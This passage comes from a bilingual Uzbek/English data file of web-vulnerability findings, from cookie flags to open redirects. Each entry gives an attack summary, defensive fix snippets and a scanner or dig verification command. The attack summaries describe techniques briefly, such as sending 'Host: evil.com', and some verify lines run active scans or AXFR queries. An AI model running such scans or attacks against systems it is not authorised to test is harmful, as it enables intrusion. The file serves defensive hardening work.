      uz: 'HttpOnly bo‘lmasa XSS orqali sessiya cookie’si o‘qiladi; Secure bo‘lmasa u HTTP orqali ham ketib, Wi-Fi tinglovchisiga tushadi; SameSite bo‘lmasa CSRF osonlashadi. Bitta zaiflik boshqalarini kuchaytiradi.',
      en: 'Without HttpOnly an XSS reads the session cookie; without Secure it also travels over HTTP and leaks to a network listener; without SameSite CSRF gets easier. One missing flag amplifies the others.'
    },
    fix: [
      { tool: 'go', code: 'http.SetCookie(w, &http.Cookie{\n	Name: "sid", Value: v, Path: "/",\n	HttpOnly: true, Secure: true, SameSite: http.SameSiteLaxMode,\n	MaxAge: 3600,\n})' },
      { tool: 'node', code: 'res.cookie(\'sid\', v, { httpOnly: true, secure: true, sameSite: \'lax\', maxAge: 3600000 });' },
      { tool: 'nginx', code: 'proxy_cookie_flags ~ secure httponly samesite=lax;  # nginx >= 1.19.3' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'directory-listing',
    severity: 'low',
    title: { uz: 'Katalog ro‘yxati ochiq (directory listing)', en: 'Directory listing enabled' },
    attack: {
      uz: 'Server papka ichini ro‘yxat qilib bersa, xaker zaxira fayllar, eski skriptlar, yuklangan hujjatlarni ko‘rib chiqadi va keyingi hujum uchun nishon topadi. O‘z-o‘zidan buzilish emas, lekin ma’lumot sizib chiqishini osonlashtiradi.',
      en: 'When the server lists a directory, the attacker browses backups, old scripts and uploaded documents and finds the next target. Not a break by itself, but it makes disclosure easy.'
    },
    fix: [
      { tool: 'nginx', code: 'autoindex off;' },
      { tool: 'apache', code: 'Options -Indexes' },
      { tool: 'caddy', code: 'file_server  # remove the \'browse\' option to disable listing' }
    ],
    verify: 'sift dirbust https://example.com'
  },
  {
    slug: 'information-disclosure',
    severity: 'low',
    title: { uz: 'Ma’lumot sizib chiqishi (banner, stack trace)', en: 'Information disclosure (banners, stack traces)' },
    attack: {
      uz: 'Javob sarlavhalari va xato sahifalari server versiyasi, framework, fayl yo‘llari va ba’zan SQL so‘rovini ko‘rsatadi. Xaker aynan shu versiyadagi ma’lum CVE’ni tanlaydi.',
      en: 'Response headers and error pages reveal server versions, frameworks, file paths and sometimes SQL. The attacker picks the exact CVE that matches the version.'
    },
    fix: [
      { tool: 'nginx', code: 'server_tokens off;\nproxy_hide_header X-Powered-By;' },
      { tool: 'apache', code: 'ServerTokens Prod\nServerSignature Off\nHeader unset X-Powered-By' },
      { tool: 'go', code: '// log the detail, return a generic message\nlog.Printf("scan failed: %v", err)\nhttp.Error(w, "internal error", http.StatusInternalServerError)' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'debug-mode',
    severity: 'medium',
    title: { uz: 'Debug rejimi ochiq', en: 'Debug mode exposed' },
    attack: {
      uz: 'DEBUG=true bo‘lsa, xato sahifasi kod, konfiguratsiya, cookie va ba’zan muhit o‘zgaruvchilarini ko‘rsatadi; /debug/pprof yoki /actuator esa profil, heap va goroutine’larni ochadi. Bu ma’lumot hujumga to‘g‘ridan-to‘g‘ri ko‘maklashadi.',
      en: 'With DEBUG=true an error page shows code, settings, cookies and sometimes environment variables; /debug/pprof or /actuator exposes profiles, heap and goroutines. That information directly aids an attack.'
    },
    fix: [
      { tool: 'django', code: 'DEBUG = False\nALLOWED_HOSTS = [\'example.com\']' },
      { tool: 'go', code: '// never register pprof on a public mux\nif os.Getenv("DEBUG") == "1" {\n	mux.Handle("/debug/pprof/", http.DefaultServeMux)\n}' },
      { tool: 'nginx', code: 'location ~ ^/(debug|pprof|actuator|metrics) { deny all; }' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'exposed-admin-panel',
    severity: 'high',
    title: { uz: 'Ochiq admin panel', en: 'Exposed admin panel' },
    attack: {
      uz: 'phpMyAdmin, /admin, /actuator yoki Jenkins paneli internetga ochiq bo‘lsa, xaker parolni brute-force qiladi yoki eski versiyadagi CVE’ni qo‘llaydi. Panel egallansa, butun tizim egallanadi.',
      en: 'A phpMyAdmin, /admin, /actuator or Jenkins panel reachable from the internet invites password brute force or an old-version CVE. Whoever owns the panel owns the system.'
    },
    fix: [
      { tool: 'nginx', code: 'location /admin/ {\n    allow 10.0.0.0/8;   # VPN or office range\n    deny all;\n    proxy_pass http://127.0.0.1:8081/;\n}' },
      { tool: 'caddy', code: '@admin path /admin/* /phpmyadmin/*\nrespond @admin "not found" 404' },
      { tool: 'go', code: 'mux.Handle("/admin/", requireAdmin(requireMFA(adminHandler)))' }
    ],
    verify: 'sift dirbust https://example.com'
  },
  {
    slug: 'default-credentials',
    severity: 'critical',
    title: { uz: 'Standart parollar', en: 'Default credentials' },
    attack: {
      uz: 'admin/admin, root/root kabi zavod parollari o‘zgarmasa, xaker birinchi urinishda kiradi. Bu router, panel, database va IoT qurilmalarida eng keng tarqalgan sabab.',
      en: 'Unchanged factory passwords like admin/admin or root/root let the attacker in on the first try. It is the most common way into routers, panels, databases and IoT devices.'
    },
    fix: [
      { tool: 'nginx', code: 'location /admin/ {\n    auth_basic "restricted";\n    auth_basic_user_file /etc/nginx/.htpasswd;  # htpasswd -B -c .htpasswd admin\n}' },
      { tool: 'go', code: '// refuse the shipped password even if it matches the hash\nif pw == defaultPassword {\n	return errMustChange\n}\nif bcrypt.CompareHashAndPassword(user.Hash, []byte(pw)) != nil {\n	return errBadLogin\n}' }
    ],
    verify: 'sift pentest https://example.com --active'
  },
  {
    slug: 'dns-zone-transfer',
    severity: 'medium',
    title: { uz: 'DNS zona transferi ochiq (AXFR)', en: 'DNS zone transfer allowed (AXFR)' },
    attack: {
      uz: 'Nameserver AXFR’ga ruxsat bersa, xaker butun zonani — barcha subdomenlar, ichki hostlar, email va VPN manzillarini — bitta so‘rovda yuklab oladi. Bu keyingi hujumlar uchun xarita beradi.',
      en: 'If the nameserver answers AXFR, the attacker downloads the whole zone in one request: every subdomain, internal host, mail and VPN address. It is a map for the next attack.'
    },
    fix: [
      { tool: 'bind', code: 'zone "example.com" {\n    type master;\n    file "/etc/bind/db.example.com";\n    allow-transfer { none; };   # only real secondaries, by IP\n};' },
      { tool: 'provider', code: '# in Cloudflare/Route53: do not enable AXFR; delegate only to servers you run' }
    ],
    verify: 'dig AXFR example.com @ns1.example.com'
  },
  {
    slug: 'subdomain-takeover',
    severity: 'high',
    title: { uz: 'Subdomain takeover (dangling DNS)', en: 'Subdomain takeover (dangling DNS)' },
    attack: {
      uz: 'Subdomen CNAME’si endi mavjud bo‘lmagan xizmatga (herokudns.com, github.io, s3 bucket) ishora qilsa, xaker o‘sha nomni o‘ziga band qilib, sizning domeningiz ostida o‘z sahifasini ochadi. Cookie, email va ishonch o‘g‘irlanadi.',
      en: 'When a subdomain’s CNAME points at a service no longer claimed (herokudns.com, github.io, an S3 bucket), the attacker claims that name and serves their page under your domain. Cookies, email and trust are stolen.'
    },
    fix: [
      { tool: 'dns', code: '# dangling record: remove it or point it at a resource you control\nold.example.com. 300 IN CNAME unclaimed.herokudns.com.  ->  delete' },
      { tool: 'terraform', code: 'resource "cloudflare_record" "old" {\n  name  = "old"\n  value = "unclaimed.herokudns.com"\n  # delete this block, or point it at a service you own\n}' },
      { tool: 'ci', code: '# fail the pipeline on dangling CNAMEs\nfor s in $(cat subdomains.txt); do\n  dig +short CNAME "$s" | grep -q unclaimed && echo "DANGLING $s" && exit 1\ndone' }
    ],
    verify: 'sift subdomain example.com'
  },
  {
    slug: 'security-headers',
    severity: 'low',
    title: { uz: 'Qo‘shimcha xavfsizlik sarlavhalari yo‘q', en: 'Missing security headers' },
    attack: {
      uz: 'X-Content-Type-Options: nosniff bo‘lmasa brauzer faylni MIME turini “taxmin qilib” boshqacha bajaradi (masalan yuklangan rasmni HTML/JS sifatida). Referrer-Policy yo‘qligi tokenli URL’larni tashqi saytlarga sizdiradi, Permissions-Policy esa kamera/mikrofon kabi API’larni ochiq qoldiradi.',
      en: 'Without X-Content-Type-Options: nosniff the browser sniffs a file’s MIME type and may run an uploaded image as HTML/JS. Without Referrer-Policy, token-bearing URLs leak to external sites; without Permissions-Policy, camera/microphone APIs stay available.'
    },
    fix: [
      { tool: 'nginx', code: 'add_header X-Content-Type-Options nosniff always;\nadd_header Referrer-Policy strict-origin-when-cross-origin always;\nadd_header Permissions-Policy "camera=(), microphone=(), geolocation=()" always;' },
      { tool: 'node', code: 'app.use(helmet({ referrerPolicy: { policy: \'strict-origin-when-cross-origin\' } }));' },
      { tool: 'go', code: 'w.Header().Set("X-Content-Type-Options", "nosniff")\nw.Header().Set("Referrer-Policy", "strict-origin-when-cross-origin")\nw.Header().Set("Permissions-Policy", "camera=(), microphone=(), geolocation=()")' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'missing-sri',
    severity: 'low',
    title: { uz: 'Subresource Integrity (SRI) yo‘q', en: 'Missing Subresource Integrity' },
    attack: {
      uz: 'CDN’dan kelgan script buzilsa (yoki CDN egallansa), brauzer uni sizning sahifangizda ishonchli kodday bajaradi. SRI hash esa fayl o‘zgargan zahoti bloklaydi.',
      en: 'If a CDN-hosted script is compromised (or the CDN is taken over), the browser runs it with your page’s trust. An SRI hash blocks it the moment the file changes.'
    },
    fix: [
      { tool: 'html', code: '<script src="https://cdn.example.com/lib.js"\n        integrity="sha384-..." crossorigin="anonymous"></script>' },
      { tool: 'build', code: 'npx sri-toolbox dist/app.js   # or webpack SubresourceIntegrityPlugin' },
      { tool: 'nginx', code: 'add_header Content-Security-Policy "script-src \'self\' https://cdn.example.com" always;' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'mixed-content',
    severity: 'medium',
    title: { uz: 'Aralash kontent (mixed content)', en: 'Mixed content' },
    attack: {
      uz: 'HTTPS sahifa ichida HTTP’dan yuklanadigan script, rasm yoki iframe bo‘lsa, brauzer qulfni ko‘rsatadi, lekin o‘sha resurs shifrlanmagan ketadi va MITM orqali o‘zgartirilishi mumkin. Script bo‘lsa, butun sahifa xavfsizligi tushadi.',
      en: 'When an HTTPS page loads a script, image or iframe over HTTP, the browser shows a padlock but that resource travels unencrypted and can be modified by a MITM. For scripts, the whole page’s security drops.'
    },
    fix: [
      { tool: 'html', code: '<!-- https everywhere, no http:// -->\n<script src="https://cdn.example.com/app.js"></script>' },
      { tool: 'nginx', code: 'add_header Content-Security-Policy "upgrade-insecure-requests" always;' },
      { tool: 'app', code: '// find leftovers at build time\nrg -n "http://" web/ --glob \'!*.md\'' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'http-methods',
    severity: 'low',
    title: { uz: 'Xavfli HTTP metodlari ochiq (TRACE, PUT, DELETE)', en: 'Dangerous HTTP methods enabled (TRACE, PUT, DELETE)' },
    attack: {
      uz: 'TRACE bo‘lsa, xaker cookie’ni aks ettirib o‘g‘irlay oladi (XST); PUT/DELETE esa fayl yozish yoki o‘chirishga yo‘l beradi. Ko‘p serverlarda bu metodlar faqat statik fayllarga kerak bo‘ladi.',
      en: 'With TRACE the attacker reflects cookies back and steals them (XST); PUT/DELETE allow writing or deleting files. Most servers only need these for static files, if at all.'
    },
    fix: [
      { tool: 'nginx', code: 'if ($request_method !~ ^(GET|HEAD|POST)$) {\n    return 405;\n}' },
      { tool: 'apache', code: 'TraceEnable Off\n<LimitExcept GET POST HEAD>\n    Require all denied\n</LimitExcept>' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'request-smuggling',
    severity: 'high',
    title: { uz: 'HTTP request smuggling', en: 'HTTP request smuggling' },
    attack: {
      uz: 'Frontend va backend Content-Length/Transfer-Encoding’ni boshqacha talqin qilsa, xaker bitta so‘rovga ikkinchisini “yashirib” yuboradi. Natijada boshqa foydalanuvchilarning so‘rovlari bilan aralashib, keshlarni zaharlash, autentifikatsiyani chetlab o‘tish yoki javoblarni o‘g‘irlash mumkin.',
      en: 'When the frontend and backend interpret Content-Length/Transfer-Encoding differently, the attacker smuggles a second request inside the first. It mixes with other users’ requests, enabling cache poisoning, auth bypass or response theft.'
    },
    fix: [
      { tool: 'nginx', code: 'proxy_http_version 1.1;\nproxy_set_header Connection "";   # one clear policy to the backend' },
      { tool: 'app', code: '// Go\'s net/http rejects Content-Length + Transfer-Encoding ambiguity by default:\n// keep the standard library and one consistent parser end to end.\n// Node: set a body limit and a single parser in front.\nserver.headersTimeout = 20000;' },
      { tool: 'proxy', code: '# normalize at the edge and drop requests that carry both headers\n# (HAProxy: option http-buffer-request, strict h1 parsing)' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'cache-poisoning',
    severity: 'high',
    title: { uz: 'Web cache poisoning', en: 'Web cache poisoning' },
    attack: {
      uz: 'Kesh kaliti hisobga olmaydigan sarlavha yoki parametr (X-Forwarded-Host, har xil Host) javobga ta’sir qilsa, xaker bitta so‘rov bilan boshqa hamma foydalanuvchilarga xizmat qiladigan keshga zararli javobni joylaydi.',
      en: 'If a header or parameter outside the cache key (X-Forwarded-Host, Host variants) changes the response, one request lets the attacker plant a malicious response in the cache served to everyone.'
    },
    fix: [
      { tool: 'nginx', code: 'proxy_cache_key "$scheme$host$request_uri";\nproxy_cache_bypass $cookie_session;\nadd_header Cache-Control "private" always;' },
      { tool: 'varnish', code: 'sub vcl_recv {\n    if (req.http.Cookie || req.http.Authorization) { return (pass); }\n    unset req.http.X-Forwarded-Host;\n}' },
      { tool: 'cdn', code: '// strip unkeyed headers (X-Forwarded-Host, X-Original-URL) before the cache\n// and never cache responses that echo them' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'host-header-injection',
    severity: 'medium',
    title: { uz: 'Host header inyeksiyasi', en: 'Host header injection' },
    attack: {
      uz: 'Host sarlavhasi parol tiklash havolasi yoki redirect manzilida ishlatilsa, xaker Host: evil.com yuborib, foydalanuvchiga yuboriladigan havolani o‘z saytiga qaratadi va tokenni oladi.',
      en: 'When the Host header feeds a password-reset link or a redirect, the attacker sends Host: evil.com and the link mailed to the user points at their site, leaking the token.'
    },
    fix: [
      { tool: 'nginx', code: 'server_name example.com www.example.com;\nif ($host !~ ^(example\\.com|www\\.example\\.com)$) {\n    return 421;\n}' },
      { tool: 'go', code: 'if r.Host != "example.com" && r.Host != "www.example.com" {\n	http.Error(w, "bad host", http.StatusMisdirectedRequest)\n	return\n}' },
      { tool: 'node', code: 'app.set(\'trust proxy\', 1);\n// never build links from req.headers.host\nconst BASE = \'https://example.com\';' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'websocket-insecure',
    severity: 'medium',
    title: { uz: 'Xavfsiz bo‘lmagan WebSocket', en: 'Insecure WebSocket' },
    attack: {
      uz: 'ws:// (shifrsiz), Origin tekshiruvisiz yoki autentifikatsiyasiz WebSocket bo‘lsa, xaker boshqa saytdan ulanish ochib (cross-site WebSocket hijacking) foydalanuvchi cookie’si bilan ma’lumot oladi, yoki tarmoqda trafikni o‘qib o‘zgartirati.',
      en: 'A ws:// (unencrypted), Origin-unchecked or unauthenticated WebSocket lets another site open a connection with the user’s cookie (cross-site WebSocket hijacking) or lets a network attacker read and modify traffic.'
    },
    fix: [
      { tool: 'go', code: 'upgrader.CheckOrigin = func(r *http.Request) bool {\n	return r.Header.Get("Origin") == "https://example.com"\n}\nconn, err := upgrader.Upgrade(w, r, nil)' },
      { tool: 'node', code: 'const wss = new WebSocketServer({\n  server,\n  verifyClient: (info) => info.origin === \'https://example.com\' && checkAuth(info.req),\n});' },
      { tool: 'nginx', code: 'location /ws {\n    proxy_pass http://127.0.0.1:8080;\n    proxy_http_version 1.1;\n    proxy_set_header Upgrade $http_upgrade;\n    proxy_set_header Connection "upgrade";\n}' }
    ],
    verify: 'sift websocket wss://example.com/ws'
  },
  {
    slug: 'graphql-introspection',
    severity: 'low',
    title: { uz: 'GraphQL introspection ochiq', en: 'GraphQL introspection enabled' },
    attack: {
      uz: 'Introspection o‘chiq bo‘lmasa, xaker butun schema’ni — barcha query, mutation va maydonlarni — bitta so‘rovda olib, hujjatlashtirilmagan (lekin mavjud) admin mutation’larini topadi.',
      en: 'With introspection open, the attacker downloads the whole schema, every query, mutation and field, and discovers undocumented (but existing) admin mutations in one request.'
    },
    fix: [
      { tool: 'node', code: 'const server = new ApolloServer({\n  introspection: process.env.NODE_ENV !== \'production\',\n  ...\n});' },
      { tool: 'java', code: 'GraphQL.newGraphQL(schema)\n    .instrumentation(new ChainedInstrumentation(...))\n    .build();\n// disable introspection in production with NoSchemaIntrospectionCustomRule' },
      { tool: 'ci', code: '// ship only persisted queries in production\nnew ApolloServer({ persistedQueries: { cache } })' }
    ],
    verify: 'sift graphql https://example.com/graphql'
  },
  {
    slug: 'email-spoofing',
    severity: 'medium',
    title: { uz: 'Email spoofing (SPF/DKIM/DMARC yo‘q)', en: 'Email spoofing (missing SPF/DKIM/DMARC)' },
    attack: {
      uz: 'Domeningiz nomidan soxta xat yuborish mumkin bo‘lsa, xaker mijozlaringizga yoki xodimlarga phishing yuboradi: “parolni tiklash” havolasi sizning domeningizdan kelgandek ko‘rinadi. Bu ishonchni va akkauntlarni o‘g‘irlaydi.',
      en: 'If mail can be sent as your domain, the attacker phishes your customers or staff: a “reset password” link appears to come from you. It steals trust and accounts.'
    },
    fix: [
      { tool: 'dns-spf', code: 'example.com. 300 IN TXT "v=spf1 include:_spf.example.net -all"' },
      { tool: 'dns-dmarc', code: '_dmarc.example.com. 300 IN TXT "v=DMARC1; p=reject; rua=mailto:dmarc@example.com"' },
      { tool: 'dns-dkim', code: 'selector._domainkey.example.com. 300 IN TXT "v=DKIM1; k=rsa; p=MIIBIjAN..."' }
    ],
    verify: 'dig +short TXT _dmarc.example.com'
  },
  {
    slug: 'vulnerable-components',
    severity: 'high',
    title: { uz: 'Eskirgan, zaif komponentlar', en: 'Vulnerable and outdated components' },
    attack: {
      uz: 'JWT kutubxonasi, jQuery, Log4j yoki eskirgan framework ichida ma’lum CVE bo‘lsa, xaker versiyani aniqlab, tayyor exploitni qo‘llaydi. Ko‘pincha bu bir qatorlik payload bilan RCE’ga olib boradi.',
      en: 'When a JWT library, jQuery, Log4j or an old framework contains a known CVE, the attacker fingerprints the version and runs a ready exploit. It often reaches RCE with a one-line payload.'
    },
    fix: [
      { tool: 'npm', code: 'npm audit fix\nnpm outdated' },
      { tool: 'go', code: 'govulncheck ./...\ngo get -u ./... && go mod tidy' },
      { tool: 'python', code: 'pip-audit\nuv pip compile --upgrade requirements.in -o requirements.txt' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'insecure-deserialization',
    severity: 'critical',
    title: { uz: 'Xavfli deserializatsiya', en: 'Insecure deserialization' },
    attack: {
      uz: 'Ishonchsiz ma’lumot pickle.loads, unserialize yoki ObjectInputStream orqali obyektga aylantirilsa, xaker maxsus seriallashtirilgan payload bilan serverda kod bajaradi. Bu odatda to‘liq RCE (masalan gadget chain orqali).',
      en: 'When untrusted data is turned into objects by pickle.loads, unserialize or ObjectInputStream, the attacker crafts a payload that executes code on the server. It usually means full RCE through a gadget chain.'
    },
    fix: [
      { tool: 'python', code: 'import json\ndata = json.loads(body)   # instead of pickle.loads(body)\n# if a schema is needed: pydantic / dataclass validation' },
      { tool: 'php', code: '$data = json_decode($body, true);   // never unserialize($body)' },
      { tool: 'java', code: '// never ObjectInputStream on untrusted data; use JSON with a schema\n// (Jackson) and an explicit allow-list of DTO types' },
      { tool: 'node', code: 'const data = JSON.parse(body);   // not require(\'node-serialize\').unserialize' }
    ],
    verify: 'sift pentest https://example.com --active'
  },
  {
    slug: 'open-redirect',
    severity: 'medium',
    title: { uz: 'Open redirect', en: 'Open redirect' },
    attack: {
      uz: '?next=/redirect?url=… qiymati tekshirilmasdan Location sarlavhasiga qo‘yilsa, xaker sizning ishonchli domeningiz bilan boshlanadigan havolani yasaydi va foydalanuvchini phishing saytiga olib boradi. Parol tiklash oqimlarida token ham sizib ketishi mumkin.',
      en: 'When ?next=/redirect?url=… flows unchecked into the Location header, the attacker builds a link that starts on your trusted domain and lands the user on a phishing site. In password-reset flows it can leak the token too.'
    },
    fix: [
      { tool: 'node', code: 'const next = req.query.next;\nconst ok = typeof next === \'string\' && next.startsWith(\'/\') && !next.startsWith(\'//\');\nres.redirect(ok ? next : \'/\');' },
      { tool: 'go', code: 'if u, err := url.Parse(next); err != nil || u.Host != "" || u.Scheme != "" {\n	next = "/"\n}\nhttp.Redirect(w, r, next, http.StatusFound)' },
      { tool: 'django', code: 'from django.utils.http import url_has_allowed_host_and_scheme\nif url_has_allowed_host_and_scheme(next, allowed_hosts={request.get_host()}):\n    return redirect(next)\nreturn redirect(\'/\')' }
    ],
    verify: 'sift pentest https://example.com --active'
  }
];
